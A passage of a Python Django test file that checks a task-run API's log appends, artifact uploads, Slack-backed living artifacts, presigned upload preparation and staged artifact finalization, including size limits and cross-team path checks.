        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/append_log/",
            {"entries": [{"type": "info", "message": "hello"}]},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        mock_heartbeat.assert_called_once_with(agent_active=True)

    @parameterized.expand(
        [
            ("append_log", TaskRun.Status.IN_PROGRESS, {"entries": [{"type": "info", "message": "hello"}]}),
            ("clear_conversation", TaskRun.Status.COMPLETED, None),
        ]
    )
    @patch("products.tasks.backend.models.TaskRun.heartbeat_workflow")
    @patch("products.tasks.backend.storage.get_client")
    def test_log_write_refused_while_lock_contended(self, action, run_status, body, mock_get_client, mock_heartbeat):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=run_status)
        mock_get_client.return_value.lock.return_value.acquire.return_value = False

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/{action}/", body, format="json"
        )

        self.assertEqual(response.status_code, status.HTTP_503_SERVICE_UNAVAILABLE)
        self.assertEqual(response["Retry-After"], "2")
        self.assertEqual(response.json(), {"error": "Log append busy"})
        mock_heartbeat.assert_not_called()

    @patch("posthog.storage.object_storage.write")
    @patch("posthog.storage.object_storage.tag")
    def test_upload_artifacts(self, mock_tag, mock_write):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        payload = {
            "artifacts": [
                {
                    "name": "plan.md",
                    "type": "plan",
                    "content": "# Plan",
                    "content_type": "text/markdown",
                }
            ]
        }

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/artifacts/",
            payload,
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        mock_write.assert_called_once()
        mock_tag.assert_called_once()

        returned = response.json()["artifacts"][0]
        self.assertEqual(
            returned["url"],
            absolute_uri(
                f"/api/projects/{self.team.id}/tasks/{task.id}/runs/{run.id}/artifacts/{returned['id']}/download/"
            ),
        )

        run.refresh_from_db()
        self.assertEqual(len(run.artifacts), 1)
        artifact = run.artifacts[0]
        self.assertNotIn("url", artifact)
        self.assertIn("id", artifact)
        self.assertEqual(artifact["name"], "plan.md")
        self.assertEqual(artifact["type"], "plan")
        self.assertEqual(artifact["source"], "")
        self.assertIn("storage_path", artifact)
        self.assertIn(f"tasks/artifacts/team_{self.team.id}/task_{task.id}/run_{run.id}/", artifact["storage_path"])
        self.assertFalse(TaskArtifact.objects.for_team(self.team.id).filter(task_run=run).exists())

    @patch("posthog.storage.object_storage.write")
    @patch("posthog.storage.object_storage.tag")
    def test_upload_artifacts_response_omits_url_for_reference_entries(self, mock_tag, mock_write):
        task = self.create_task()
        run = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.IN_PROGRESS,
            artifacts=[
                {
                    "id": "phref_checkout",
                    "name": "Checkout funnel",
                    "type": "reference",
                    "source": "posthog_object",
                    "uploaded_at": "2026-08-20T00:00:00+00:00",
                    "uploaded_by": "agent",
                    "metadata": {
                        "reference_type": "posthog_object",
                        "object_kind": "insight",
                        "object_id": "9pQx3",
                        "source_message_ids": ["turn-1-message-1"],
                        "occurrence_count": 1,
                    },
                }
            ],
        )

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/artifacts/",
            {"artifacts": [{"name": "plan.md", "type": "plan", "content": "# Plan", "content_type": "text/markdown"}]},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        entries = {entry["id"]: entry for entry in response.json()["artifacts"]}
        # A reference artifact has no file behind it, so the response must not advertise a download link.
        self.assertNotIn("url", entries["phref_checkout"])
        uploaded = next(entry for entry in response.json()["artifacts"] if entry["type"] == "plan")
        self.assertIn("url", uploaded)

    @patch("posthog.storage.object_storage.write")
    @patch("posthog.storage.object_storage.tag")
    def test_upload_artifacts_accepts_base64_content(self, mock_tag, mock_write):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)
        binary_content = b"\x00\xffbinary"

        payload = {
            "artifacts": [
                {
                    "name": "bundle.zip",
                    "type": "user_attachment",
                    "source": "user_attachment",
                    "content": base64.b64encode(binary_content).decode("ascii"),
                    "content_encoding": "base64",
                    "content_type": "application/zip",
                }
            ]
        }

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/artifacts/",
            payload,
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        mock_write.assert_called_once()
        write_call = mock_write.call_args
        self.assertEqual(write_call.args[1], binary_content)
        self.assertEqual(write_call.args[2], {"ContentType": "application/zip"})
        mock_tag.assert_called_once()

        run.refresh_from_db()
        artifact = run.artifacts[0]
        self.assertEqual(artifact["name"], "bundle.zip")
        self.assertEqual(artifact["type"], "user_attachment")
        self.assertEqual(artifact["source"], "user_attachment")
        self.assertEqual(artifact["size"], len(binary_content))

    @patch("posthog.storage.object_storage.write")
    @patch("posthog.storage.object_storage.tag")
    def test_upload_artifacts_preserves_skill_bundle_metadata(self, mock_tag, mock_write):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)
        binary_content = b"skill zip"
        metadata = {
            "skill_name": "local-skill",
            "skill_source": "user",
            "content_sha256": "a" * 64,
            "bundle_format": "zip",
            "schema_version": 1,
        }

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/artifacts/",
            {
                "artifacts": [
                    {
                        "name": "local-skill.zip",
                        "type": "skill_bundle",
                        "source": "posthog_code_skill",
                        "content": base64.b64encode(binary_content).decode("ascii"),
                        "content_encoding": "base64",
                        "content_type": "application/zip",
                        "metadata": metadata,
                    }
                ]
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        mock_write.assert_called_once()
        mock_tag.assert_called_once()

        run.refresh_from_db()
        artifact = run.artifacts[0]
        self.assertEqual(artifact["type"], "skill_bundle")
        self.assertEqual(artifact["metadata"], metadata)

    @parameterized.expand(
        [
            ("without_metadata", None),
            (
                "with_reference_metadata",
                {
                    "reference_type": "posthog_object",
                    "object_kind": "insight",
                    "object_id": "9pQx3",
                    "source_message_ids": ["turn-1"],
                    "occurrence_count": 1,
                },
            ),
        ]
    )
    def test_upload_artifacts_rejects_skill_bundle(self, _name, metadata):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/artifacts/",
            {
                "artifacts": [
                    {
                        "name": "local-skill.zip",
                        "type": "skill_bundle",
                        "source": "posthog_code_skill",
                        "content": "c2tpbGw=",
                        "content_encoding": "base64",
                        "content_type": "application/zip",
                        **({"metadata": metadata} if metadata else {}),
                    }
                ]
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertIn("metadata", json.dumps(response.json()))

    def test_upload_artifacts_rejects_invalid_base64_content(self):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/artifacts/",
            {
                "artifacts": [
                    {
                        "name": "broken.bin",
                        "type": "user_attachment",
                        "content": "%%%not-base64%%%",
                        "content_encoding": "base64",
                    }
                ]
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)

    def test_upload_artifacts_rejects_oversized_pdf_content(self):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)
        oversized_pdf = b"a" * (TASK_RUN_PDF_ARTIFACT_MAX_SIZE_BYTES + 1)

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/artifacts/",
            {
                "artifacts": [
                    {
                        "name": "large.pdf",
                        "type": "user_attachment",
                        "source": "user_attachment",
                        "content": base64.b64encode(oversized_pdf).decode("ascii"),
                        "content_encoding": "base64",
                        "content_type": "application/pdf",
                    }
                ]
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertIn("10MB attachment limit for PDFs", json.dumps(response.json()))

    def test_upload_artifacts_requires_items(self):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/artifacts/",
            {"artifacts": []},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)

    @parameterized.expand([("open_base_version", True), ("restricted_base_version", False)])
    @patch("products.tasks.backend.logic.services.living_artifacts._slack_integration_for_mapping")
    def test_living_artifact_create_open_and_edit(self, _name, base_open, mock_integration_for_mapping):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)
        integration = Integration.objects.create(
            team=self.team,
            kind="slack",
            integration_id="T123",
            config={"scope": "chat:write,canvases:write"},
        )
        SlackThreadTaskMapping.objects.create(
            team=self.team,
            integration=integration,
            slack_workspace_id="T123",
            channel="C123",
            thread_ts="1111.1",
            task=task,
            task_run=run,
            mentioning_slack_user_id="U123",
        )
        slack = MagicMock()
        slack.api_call.side_effect = [{"canvas_id": "F123"}, {}]
        slack.chat_postMessage.return_value = {"ts": "1111.2"}
        slack_integration = MagicMock()
        slack_integration.client = slack
        slack_integration.missing_scopes.return_value = set()
        mock_integration_for_mapping.return_value = slack_integration

        create_response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/living_artifacts/",
            {
                "name": "user_activity_report.md",
                "artifact_type": "document",
                "content": "# Living report",
            },
            format="json",
        )

        self.assertEqual(create_response.status_code, status.HTTP_200_OK)
        artifact = create_response.json()
        self.assertEqual(artifact["name"], "user_activity_report.md")
        self.assertEqual(artifact["adapter"], TaskArtifact.Adapter.SLACK_CANVAS)
        self.assertEqual(artifact["location"]["kind"], "slack_canvas")
        self.assertEqual(artifact["location"]["canvas_id"], "F123")
        self.assertEqual(artifact["current_version"], 1)
        self.assertEqual(artifact["versions"][0]["adapter"], TaskArtifact.Adapter.SLACK_CANVAS)

        open_response = self.client.get(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/living_artifacts/{artifact['id']}/"
        )
        self.assertEqual(open_response.status_code, status.HTTP_200_OK)
        self.assertEqual(open_response.json()["content"], "# Living report")
        if not base_open:
            created = TaskArtifact.objects.for_team(self.team.id).get(id=artifact["id"])
            created.versions = [{**created.versions[0], "written_with_open_network": False}]
            created.save(update_fields=["versions"])

        edit_response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/living_artifacts/{artifact['id']}/edit/",
            {"content": "# Updated report"},
            format="json",
        )

        self.assertEqual(edit_response.status_code, status.HTTP_200_OK)
        updated = edit_response.json()
        self.assertEqual(updated["current_version"], 2)
        self.assertEqual([version["version"] for version in updated["versions"]], [1, 2])
        stored = TaskArtifact.objects.for_team(self.team.id).get(id=artifact["id"])
        self.assertEqual([version["written_with_open_network"] for version in stored.versions], [base_open, base_open])
        self.assertEqual(slack.api_call.call_args_list[0].args[0], "canvases.create")
        self.assertEqual(slack.api_call.call_args_list[1].args[0], "canvases.edit")

    def test_living_artifact_create_rejects_s3_adapter(self):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/living_artifacts/",
            {
                "name": "user_activity_report.md",
                "artifact_type": "document",
                "adapter": "s3",
                "content": "# Living report",
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertIn("s3", json.dumps(response.json()))

    @patch("posthog.storage.object_storage.tag")
    @patch("posthog.storage.object_storage.write")
    @patch("products.tasks.backend.logic.services.living_artifacts._slack_integration_for_mapping")
    def test_living_artifact_create_slack_file_from_base64(self, mock_integration_for_mapping, mock_write, _mock_tag):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)
        integration = Integration.objects.create(
            team=self.team,
            kind="slack",
            integration_id="T123",
            config={"scope": "chat:write,files:write"},
        )
        SlackThreadTaskMapping.objects.create(
            team=self.team,
            integration=integration,
            slack_workspace_id="T123",
            channel="C123",
            thread_ts="1111.1",
            task=task,
            task_run=run,
            mentioning_slack_user_id="U123",
        )
        slack = MagicMock()
        slack_integration = MagicMock()
        slack_integration.client = slack
        slack_integration.missing_scopes.return_value = set()
        mock_integration_for_mapping.return_value = slack_integration

        content_type = "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"
        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/living_artifacts/",
            {
                "name": "report.xlsx",
                "artifact_type": "spreadsheet",
                "adapter": "slack_file",
                "content_base64": base64.b64encode(b"workbook bytes").decode("ascii"),
                "content_type": content_type,
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        artifact = response.json()
        self.assertEqual(artifact["adapter"], TaskArtifact.Adapter.SLACK_FILE)
        self.assertEqual(artifact["location"]["kind"], "slack_file")
        self.assertEqual(artifact["location"]["delivery_status"], "pending")
        self.assertNotIn("file_id", artifact["location"])
        self.assertEqual(artifact["versions"][0]["size"], 14)
        self.assertEqual(mock_write.call_args.args[1], b"workbook bytes")
        self.assertEqual(mock_write.call_args.args[2], {"ContentType": content_type})
        slack.api_call.assert_not_called()

    def test_living_artifact_create_requires_content_or_source(self):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/living_artifacts/",
            {"name": "empty.md", "artifact_type": "document"},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)

    def _create_slack_file_living_artifact(
        self, task: Task, run: TaskRun, storage_path: str | None = None, size: int | None = None
    ):
        path = storage_path or f"{run.get_artifact_s3_prefix()}/living/doc/signups.v1.png"
        return TaskArtifact.objects.for_team(task.team_id).create(
            team_id=task.team_id,
            task=task,
            task_run=run,
            name="signups.png",
            artifact_type=TaskArtifact.ArtifactType.FILE,
            adapter=TaskArtifact.Adapter.SLACK_FILE,
            status=TaskArtifact.Status.ACTIVE,
            location={"kind": "slack_file", "storage_path": path},
            versions=[
                {
                    "version": 1,
                    "run_id": str(run.id),
                    "content_type": "image/png",
                    "location": {"kind": "slack_file", "storage_path": path},
                    **({"size": size} if size is not None else {}),
                },
                {
                    "version": 2,
                    "run_id": str(run.id),
                    "content_type": "text/markdown; charset=utf-8",
                    "location": {"kind": "slack_canvas"},
                    "content": "# Weekly signups",
                },
            ],
            current_version=2,
        )

    @parameterized.expand(
        [
            ("stored_file", 1, b"png bytes", "image/png"),
            ("version_text", 2, b"# Weekly signups", "text/markdown; charset=utf-8"),
        ]
    )
    @patch("posthog.storage.object_storage.read_bytes")
    def test_living_artifact_version_content(self, _name, version, expected_body, expected_type, mock_read_bytes):
        mock_read_bytes.return_value = b"png bytes"
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)
        artifact = self._create_slack_file_living_artifact(task, run)

        response = self.client.get(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/living_artifacts/{artifact.id}/versions/{version}/"
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.content, expected_body)
        self.assertEqual(response["Content-Type"], expected_type)
        self.assertEqual(response["Content-Disposition"], 'attachment; filename="signups.png"')

    @parameterized.expand(
        [
            ("download_stored_file_redirects", 1, "?download=true", None, 302),
            ("download_text_streams", 2, "?download=true", None, 200),
            ("preview_over_limit_is_refused", 1, "", 26 * 1024 * 1024, 413),
            ("download_over_limit_redirects", 1, "?download=1", 26 * 1024 * 1024, 302),
        ]
    )
    @patch("posthog.storage.object_storage.get_presigned_url")
    @patch("posthog.storage.object_storage.read_bytes")
    def test_living_artifact_version_download(
        self, _name, version, query, size, expected_status, mock_read_bytes, mock_presign
    ):
        mock_presign.return_value = "https://storage.example.com/signups.v1.png?signature=fake"
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)
        artifact = self._create_slack_file_living_artifact(task, run, size=size)

        response = self.client.get(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/living_artifacts/{artifact.id}/versions/{version}/{query}"
        )

        self.assertEqual(response.status_code, expected_status)
        if expected_status == 302:
            self.assertEqual(response["Location"], mock_presign.return_value)
            self.assertEqual(mock_presign.call_args.kwargs["content_disposition"], 'attachment; filename="signups.png"')
        if expected_status == 200:
            self.assertEqual(response.content, b"# Weekly signups")
        mock_read_bytes.assert_not_called()

    @parameterized.expand(
        [
            ("unknown_version",),
            ("other_team",),
            ("other_task",),
            ("unknown_run",),
            ("path_outside_task",),
        ]
    )
    @patch("posthog.storage.object_storage.read_bytes")
    def test_living_artifact_version_content_not_found(self, case, mock_read_bytes):
        mock_read_bytes.return_value = b"png bytes"
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)
        artifact = self._create_slack_file_living_artifact(task, run)
        version = 1
        url_task, url_run = task, str(run.id)
        if case == "unknown_version":
            version = 3
        elif case == "other_team":
            other_team = Team.objects.create(organization=Organization.objects.create(name="Other Org"), name="Other")
            other_task = Task.objects.create(
                team=other_team, title="Other", description="", origin_product=Task.OriginProduct.USER_CREATED
            )
            other_run = TaskRun.objects.create(task=other_task, team=other_team, status=TaskRun.Status.IN_PROGRESS)
            artifact = self._create_slack_file_living_artifact(other_task, other_run)
            url_task, url_run = other_task, str(other_run.id)
        elif case == "other_task":
            other_task = self.create_task()
            other_run = TaskRun.objects.create(task=other_task, team=self.team, status=TaskRun.Status.IN_PROGRESS)
            artifact = self._create_slack_file_living_artifact(other_task, other_run)
        elif case == "unknown_run":
            url_run = str(uuid.uuid4())
        elif case == "path_outside_task":
            other_task = self.create_task()
            other_run = TaskRun.objects.create(task=other_task, team=self.team, status=TaskRun.Status.IN_PROGRESS)
            artifact = self._create_slack_file_living_artifact(
                task, run, storage_path=f"{other_run.get_artifact_s3_prefix()}/living/doc/secret.v1.png"
            )

        response = self.client.get(
            f"/api/projects/@current/tasks/{url_task.id}/runs/{url_run}/living_artifacts/{artifact.id}/versions/{version}/"
        )

        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)
        mock_read_bytes.assert_not_called()

    @patch("posthog.storage.object_storage.get_presigned_post")
    def test_prepare_artifact_uploads(self, mock_get_presigned_post):
        mock_get_presigned_post.return_value = {
            "url": "https://example-bucket.s3.amazonaws.com",
            "fields": {"key": "placeholder", "policy": "policy", "x-amz-signature": "sig"},
        }
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/artifacts/prepare_upload/",
            {
                "artifacts": [
                    {
                        "name": "spec.pdf",
                        "type": "user_attachment",
                        "source": "user_attachment",
                        "size": 4096,
                        "content_type": "application/pdf",
                    }
                ]
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        data = response.json()
        self.assertEqual(len(data["artifacts"]), 1)
        prepared = data["artifacts"][0]
        self.assertIn("id", prepared)
        self.assertEqual(prepared["name"], "spec.pdf")
        self.assertEqual(prepared["type"], "user_attachment")
        self.assertEqual(prepared["source"], "user_attachment")
        self.assertEqual(prepared["size"], 4096)
        self.assertEqual(prepared["content_type"], "application/pdf")
        self.assertIn(f"tasks/artifacts/team_{self.team.id}/task_{task.id}/run_{run.id}/", prepared["storage_path"])
        self.assertEqual(prepared["presigned_post"]["url"], "https://example-bucket.s3.amazonaws.com")
        self.assertIn("expires_in", prepared)

        self.assertEqual(mock_get_presigned_post.call_args.args[0], prepared["storage_path"])
        get_presigned_post_kwargs = mock_get_presigned_post.call_args.kwargs
        self.assertEqual(get_presigned_post_kwargs["expiration"], 3600)
        self.assertEqual(get_presigned_post_kwargs["conditions"], [["content-length-range", 0, 4096 + 65536]])

    @patch("posthog.storage.object_storage.get_presigned_post")
    def test_prepare_artifact_uploads_preserves_skill_bundle_metadata(self, mock_get_presigned_post):
        mock_get_presigned_post.return_value = {
            "url": "https://example-bucket.s3.amazonaws.com",
            "fields": {"key": "placeholder", "policy": "policy", "x-amz-signature": "sig"},
        }
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)
        metadata = {
            "skill_name": "local-skill",
            "skill_source": "repo",
            "content_sha256": "b" * 64,
            "bundle_format": "zip",
            "schema_version": 1,
        }

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/artifacts/prepare_upload/",
            {
                "artifacts": [
                    {
                        "name": "local-skill.zip",
                        "type": "skill_bundle",
                        "source": "posthog_code_skill",
                        "size": 4096,
                        "content_type": "application/zip",
                        "metadata": metadata,
                    }
                ]
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        prepared = response.json()["artifacts"][0]
        self.assertEqual(prepared["type"], "skill_bundle")
        self.assertEqual(prepared["metadata"], metadata)

    def test_prepare_artifact_uploads_rejects_oversized_size(self):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/artifacts/prepare_upload/",
            {
                "artifacts": [
                    {
                        "name": "huge.bin",
                        "type": "user_attachment",
                        "source": "user_attachment",
                        "size": TASK_RUN_ARTIFACT_MAX_SIZE_BYTES + 1,
                        "content_type": "application/octet-stream",
                    }
                ]
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)

    def test_prepare_artifact_uploads_rejects_oversized_pdf_size(self):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/artifacts/prepare_upload/",
            {
                "artifacts": [
                    {
                        "name": "large.pdf",
                        "type": "user_attachment",
                        "source": "user_attachment",
                        "size": TASK_RUN_PDF_ARTIFACT_MAX_SIZE_BYTES + 1,
                        "content_type": "application/pdf",
                    }
                ]
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertIn("10MB attachment limit for PDFs", json.dumps(response.json()))

    def test_prepare_staged_artifact_uploads_rejects_oversized_size(self):
        task = self.create_task()

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/staged_artifacts/prepare_upload/",
            {
                "artifacts": [
                    {
                        "name": "huge.bin",
                        "type": "user_attachment",
                        "source": "user_attachment",
                        "size": TASK_RUN_ARTIFACT_MAX_SIZE_BYTES + 1,
                        "content_type": "application/octet-stream",
                    }
                ]
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)

    def test_prepare_staged_artifact_uploads_rejects_oversized_pdf_size(self):
        task = self.create_task()

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/staged_artifacts/prepare_upload/",
            {
                "artifacts": [
                    {
                        "name": "large.pdf",
                        "type": "user_attachment",
                        "source": "user_attachment",
                        "size": TASK_RUN_PDF_ARTIFACT_MAX_SIZE_BYTES + 1,
                        "content_type": "application/pdf",
                    }
                ]
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertIn("10MB attachment limit for PDFs", json.dumps(response.json()))

    @patch("posthog.storage.object_storage.get_presigned_post")
    def test_prepare_staged_artifact_uploads(self, mock_get_presigned_post):
        mock_get_presigned_post.return_value = {
            "url": "https://example-bucket.s3.amazonaws.com",
            "fields": {"key": "placeholder", "policy": "policy", "x-amz-signature": "sig"},
        }
        task = self.create_task()

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/staged_artifacts/prepare_upload/",
            {
                "artifacts": [
                    {
                        "name": "spec.pdf",
                        "type": "user_attachment",
                        "source": "user_attachment",
                        "size": 4096,
                        "content_type": "application/pdf",
                    }
                ]
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        prepared = response.json()["artifacts"][0]
        self.assertEqual(prepared["name"], "spec.pdf")
        self.assertEqual(prepared["type"], "user_attachment")
        self.assertEqual(prepared["source"], "user_attachment")
        self.assertNotIn("metadata", prepared)
        self.assertIn(f"tasks/artifacts/team_{self.team.id}/task_{task.id}/staged/", prepared["storage_path"])
        self.assertEqual(mock_get_presigned_post.call_args.args[0], prepared["storage_path"])

    @patch("posthog.storage.object_storage.head_object")
    @patch("posthog.storage.object_storage.tag")
    def test_finalize_staged_artifact_uploads(self, mock_tag, mock_head_object):
        mock_head_object.return_value = {"ContentLength": 4096, "ContentType": "application/pdf"}
        task = self.create_task()
        artifact_id = uuid.uuid4().hex
        storage_path = f"tasks/artifacts/team_{self.team.id}/task_{task.id}/staged/{artifact_id}/spec.pdf"

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/staged_artifacts/finalize_upload/",
            {
                "artifacts": [
                    {
                        "id": artifact_id,
                        "name": "spec.pdf",
                        "type": "user_attachment",
                        "source": "user_attachment",
                        "storage_path": storage_path,
                        "content_type": "application/pdf",
                    }
                ]
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        mock_head_object.assert_called_once_with(storage_path)
        mock_tag.assert_called_once()
        finalized_artifact = response.json()["artifacts"][0]
        self.assertEqual(finalized_artifact["id"], artifact_id)
        cached_artifacts, missing_artifact_ids = get_task_staged_artifacts(task, [artifact_id])
        self.assertEqual(missing_artifact_ids, [])
        self.assertEqual(cached_artifacts, [finalized_artifact])

    @patch("posthog.storage.object_storage.head_object")
    def test_finalize_staged_artifact_uploads_rejects_invalid_storage_path(self, mock_head_object):
        task = self.create_task()
        artifact_id = uuid.uuid4().hex

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/staged_artifacts/finalize_upload/",
            {
                "artifacts": [
                    {
                        "id": artifact_id,
                        "name": "spec.pdf",
                        "type": "user_attachment",
                        "source": "user_attachment",
                        "storage_path": f"tasks/artifacts/team_{self.team.id}/task_other/staged/{artifact_id}/spec.pdf",
                        "content_type": "application/pdf",
                    }
                ]
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertEqual(response.json()["error"], "Artifact storage path is invalid for this task")
        mock_head_object.assert_not_called()

    @patch("posthog.storage.object_storage.head_object")
    @patch("posthog.storage.object_storage.tag")
    def test_finalize_staged_artifact_uploads_is_atomic_for_partial_failures(self, mock_tag, mock_head_object):
        mock_head_object.side_effect = [
            {"ContentLength": 4096, "ContentType": "application/pdf"},
            None,
        ]
        task = self.create_task()
        artifact_id_1 = uuid.uuid4().hex
        artifact_id_2 = uuid.uuid4().hex

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/staged_artifacts/finalize_upload/",
            {
                "artifacts": [
                    {
                        "id": artifact_id_1,
                        "name": "one.pdf",
                        "type": "user_attachment",
                        "source": "user_attachment",
                        "storage_path": (
                            f"tasks/artifacts/team_{self.team.id}/task_{task.id}/staged/{artifact_id_1}/one.pdf"
                        ),
                        "content_type": "application/pdf",
                    },
                    {
                        "id": artifact_id_2,
                        "name": "two.pdf",
                        "type": "user_attachment",
                        "source": "user_attachment",
                        "storage_path": (
                            f"tasks/artifacts/team_{self.team.id}/task_{task.id}/staged/{artifact_id_2}/two.pdf"
                        ),
                        "content_type": "application/pdf",
                    },
                ]
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        cached_artifacts, missing_artifact_ids = get_task_staged_artifacts(task, [artifact_id_1, artifact_id_2])
        self.assertEqual(cached_artifacts, [])
        self.assertEqual(sorted(missing_artifact_ids), sorted([artifact_id_1, artifact_id_2]))
        mock_tag.assert_not_called()

    @patch("posthog.storage.object_storage.head_object")
    @patch("posthog.storage.object_storage.tag")
    def test_finalize_artifact_uploads(self, mock_tag, mock_head_object):
        mock_head_object.return_value = {"ContentLength": 4096, "ContentType": "application/pdf"}
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)
        artifact_id = uuid.uuid4().hex
        storage_path = f"{run.get_artifact_s3_prefix()}/{artifact_id[:8]}_spec.pdf"

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/artifacts/finalize_upload/",
            {
                "artifacts": [
                    {
                        "id": artifact_id,
                        "name": "spec.pdf",
                        "type": "user_attachment",
                        "source": "user_attachment",
                        "storage_path": storage_path,
                        "content_type": "application/pdf",
                        "uploaded_by": "agent",
                        "uploaded_by_user_id": 999999,
                    }
                ]
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        mock_head_object.assert_called_once_with(storage_path)
        mock_tag.assert_called_once()

        returned = response.json()["artifacts"][0]
        self.assertEqual(
            returned["url"],
            absolute_uri(
                f"/api/projects/{self.team.id}/tasks/{task.id}/runs/{run.id}/artifacts/{artifact_id}/download/"
            ),
        )

        run.refresh_from_db()
        self.assertEqual(len(run.artifacts), 1)
        artifact = run.artifacts[0]
        self.assertEqual(artifact["id"], artifact_id)
        self.assertEqual(artifact["name"], "spec.pdf")
